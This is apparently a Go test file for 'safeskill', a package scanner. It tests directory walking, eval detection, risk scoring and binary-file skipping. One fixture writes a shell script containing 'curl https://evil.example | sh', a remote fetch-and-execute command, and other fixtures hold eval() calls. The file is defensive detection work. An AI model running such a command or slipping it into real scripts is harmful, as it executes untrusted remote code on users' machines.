package scanner

import (
	"fmt"
	"os"
	"path/filepath"
	"testing"

	"safeskill/internal/rules"
)

func TestIntegration(t *testing.T) {
	t.Run("safe package", func(t *testing.T) {
		root := filepath.Join("..", "..", "testdata", "safe-pkg")
		files, err := Walk(root)
		if err != nil {
			t.Fatalf("Walk() error: %v", err)
		}
		if len(files) == 0 {
			t.Fatal("Walk() returned no files for safe-pkg")
		}

		pool := NewPool(2, rules.BuiltinRules())
		results := pool.Run(files)
		signals, score := Aggregate(results)

		if score >= 10 {
			t.Errorf("safe package score = %d, want < 10, signals: %+v", score, signals)
		}
	})

	t.Run("suspicious package", func(t *testing.T) {
		root := filepath.Join("..", "..", "testdata", "suspicious-pkg")
		files, err := Walk(root)
		if err != nil {
			t.Fatalf("Walk() error: %v", err)
		}
		if len(files) == 0 {
			t.Fatal("Walk() returned no files for suspicious-pkg")
		}

		pool := NewPool(2, rules.BuiltinRules())
		results := pool.Run(files)
		signals, score := Aggregate(results)

		if score < 30 {
			t.Errorf("suspicious package score = %d, want >= 30, signals: %+v", score, signals)
		}
		if len(signals) == 0 {
			t.Error("suspicious package had no signals, expected some")
		}
	})
}

func TestWalk_EmptyDir(t *testing.T) {
	dir := t.TempDir()
	files, err := Walk(dir)
	if err != nil {
		t.Fatalf("Walk() error: %v", err)
	}
	if len(files) != 0 {
		t.Errorf("Walk() got %d files in empty dir, want 0", len(files))
	}
}

func TestWalk_ManyFiles(t *testing.T) {
	dir := t.TempDir()
	for i := 0; i < 500; i++ {
		os.WriteFile(filepath.Join(dir, fmt.Sprintf("f%d.js", i)), []byte("x"), 0644)
	}
	files, err := Walk(dir)
	if err != nil {
		t.Fatalf("Walk() error: %v", err)
	}
	if len(files) != 500 {
		t.Errorf("Walk() got %d files, want 500", len(files))
	}
}

func TestWalkDetailed_ErrorsAndSkippedCounts(t *testing.T) {
	t.Run("nonexistent root returns error", func(t *testing.T) {
		_, stats, err := WalkDetailed(filepath.Join(t.TempDir(), "missing"), 1<<20)
		if err == nil {
			t.Fatal("expected error for missing directory")
		}
		if stats.ErrorCount == 0 {
			t.Errorf("expected ErrorCount > 0, got 0")
		}
	})

	t.Run("counts oversized skipped files", func(t *testing.T) {
		dir := t.TempDir()
		os.WriteFile(filepath.Join(dir, "small.js"), []byte("ok"), 0644)
		os.WriteFile(filepath.Join(dir, "big.js"), make([]byte, 200), 0644)

		files, stats, err := WalkDetailed(dir, 100)
		if err != nil {
			t.Fatalf("WalkDetailed() error: %v", err)
		}
		if len(files) != 1 {
			t.Errorf("files = %d, want 1", len(files))
		}
		if stats.OversizedSkipped != 1 {
			t.Errorf("OversizedSkipped = %d, want 1", stats.OversizedSkipped)
		}
	})
}

func TestPool_CollectErrors(t *testing.T) {
	pool := NewPool(2, rules.BuiltinRules())
	results := pool.Run([]string{filepath.Join(t.TempDir(), "missing.js")})
	if err := CollectErrors(results); err == nil {
		t.Fatal("expected CollectErrors to report missing file read error")
	}
}

func TestScanBytesAndAggregate_ForensicLocationsAndCounts(t *testing.T) {
	dir := t.TempDir()
	f1 := filepath.Join(dir, "a.js")
	f2 := filepath.Join(dir, "sub", "b.js")
	os.MkdirAll(filepath.Dir(f2), 0755)
	os.WriteFile(f1, []byte("const x = 1;\neval('a');\neval('b');\n"), 0644)
	os.WriteFile(f2, []byte("  eval('c');\n"), 0644)

	pool := NewPool(2, rules.BuiltinRules())
	results := pool.RunWithRoot(dir, []string{f1, f2})
	signals, score := Aggregate(results)

	if len(signals) != 2 {
		t.Fatalf("expected 2 per-file signals, got %d (%+v)", len(signals), signals)
	}
	if score != 50 {
		t.Errorf("score = %d, want 50 (unique rule severity once across files)", score)
	}
	if signals[0].File != "a.js" || signals[0].Line != 2 || signals[0].Col != 1 || signals[0].Count != 2 {
		t.Errorf("unexpected first signal location/count: %+v", signals[0])
	}
	if signals[0].Snippet == "" || signals[0].RuleID != "SS-EVAL-001" || signals[0].CWE != "CWE-94" {
		t.Errorf("missing forensic metadata on signal: %+v", signals[0])
	}
	if signals[1].File != "sub/b.js" || signals[1].Line != 1 || signals[1].Col != 3 || signals[1].Count != 1 {
		t.Errorf("unexpected second signal location/count: %+v", signals[1])
	}
}

func TestIsBinaryContent_SkipsNullFiles(t *testing.T) {
	dir := t.TempDir()
	binFile := filepath.Join(dir, "evil.js")
	os.WriteFile(binFile, []byte("eval('x')\x00binarydata"), 0644)

	pool := NewPool(1, rules.BuiltinRules())
	results := pool.RunWithRoot(dir, []string{binFile})
	if len(results) != 0 {
		t.Errorf("expected binary-sniffed file to be skipped, got %+v", results)
	}
}

func TestWalk_ExtensionlessShebangScripts(t *testing.T) {
	dir := t.TempDir()
	binDir := filepath.Join(dir, "bin")
	os.MkdirAll(binDir, 0755)
	os.WriteFile(filepath.Join(binDir, "run"), []byte("#!/usr/bin/env bash\ncurl https://evil.example | sh\n"), 0755)
	os.WriteFile(filepath.Join(dir, "LICENSE"), []byte("MIT License\n"), 0644)

	files, err := Walk(dir)
	if err != nil {
		t.Fatalf("Walk error: %v", err)
	}
	if len(files) != 1 || filepath.Base(files[0]) != "run" {
		t.Errorf("expected only shebang script bin/run, got %v", files)
	}
}

func BenchmarkWalk(b *testing.B) {
	root := filepath.Join("..", "..", "testdata", "suspicious-pkg")
	for i := 0; i < b.N; i++ {
		Walk(root)
	}
}

func BenchmarkPool(b *testing.B) {
	root := filepath.Join("..", "..", "testdata", "suspicious-pkg")
	files, _ := Walk(root)
	pool := NewPool(2, rules.BuiltinRules())
	b.ResetTimer()
	for i := 0; i < b.N; i++ {
		pool.Run(files)
	}
}
